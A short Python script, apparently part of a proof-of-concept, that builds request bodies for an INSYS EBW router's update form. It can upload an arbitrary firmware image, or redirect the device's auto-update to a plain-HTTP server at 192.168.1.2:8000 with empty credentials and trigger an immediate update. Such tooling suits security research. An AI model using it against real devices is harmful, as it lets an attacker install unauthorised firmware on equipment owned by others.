#!/usr/bin/env python3
"""Build multipart/form-data bodies for the INSYS EBW update form (cgi_c_update).

usage: python3 -I mk_multipart.py <image file> <out body file>            # upload form, field name "update"
       python3 -I mk_multipart.py autoupdate <out body file>              # auto-update settings form
Prints the Content-Type header to use (boundary included).
"""
import os
import sys

BOUNDARY = "----B0607pocboundary"

# the fields of the vendor form (lib/libmoros.so): enable automatic update, update server on plain HTTP,
# manual timing, and set update_now=1 ("search for updates now"); system_auto_update is the submit button
AUTOUPDATE_FIELDS = [("start_auto_update", "1"), ("protocol", "http"), ("uri", "192.168.1.2/ebw"),
                     ("port", "8000"), ("timing_type", "manual"), ("time_hour", "15"), ("time_min", "0"),
                     ("username", ""), ("password", ""), ("update_now", "1"), ("system_auto_update", "1")]


def main():
    if sys.argv[1] == "autoupdate":
        dst = sys.argv[2]
        body = b"".join(
            (f"--{BOUNDARY}\r\nContent-Disposition: form-data; name=\"{n}\"\r\n\r\n{v}\r\n").encode()
            for n, v in AUTOUPDATE_FIELDS) + f"--{BOUNDARY}--\r\n".encode()
    else:
        src, dst = sys.argv[1], sys.argv[2]
        data = open(src, "rb").read()
        body = (f"--{BOUNDARY}\r\n"
                f'Content-Disposition: form-data; name="update"; filename="{os.path.basename(src)}"\r\n'
                f"Content-Type: application/octet-stream\r\n\r\n").encode() + data + \
               f"\r\n--{BOUNDARY}--\r\n".encode()
    open(dst, "wb").write(body)
    print(f"Content-Type: multipart/form-data; boundary={BOUNDARY}")
    print(f"body: {len(body)} bytes -> {dst}")


if __name__ == "__main__":
    main()
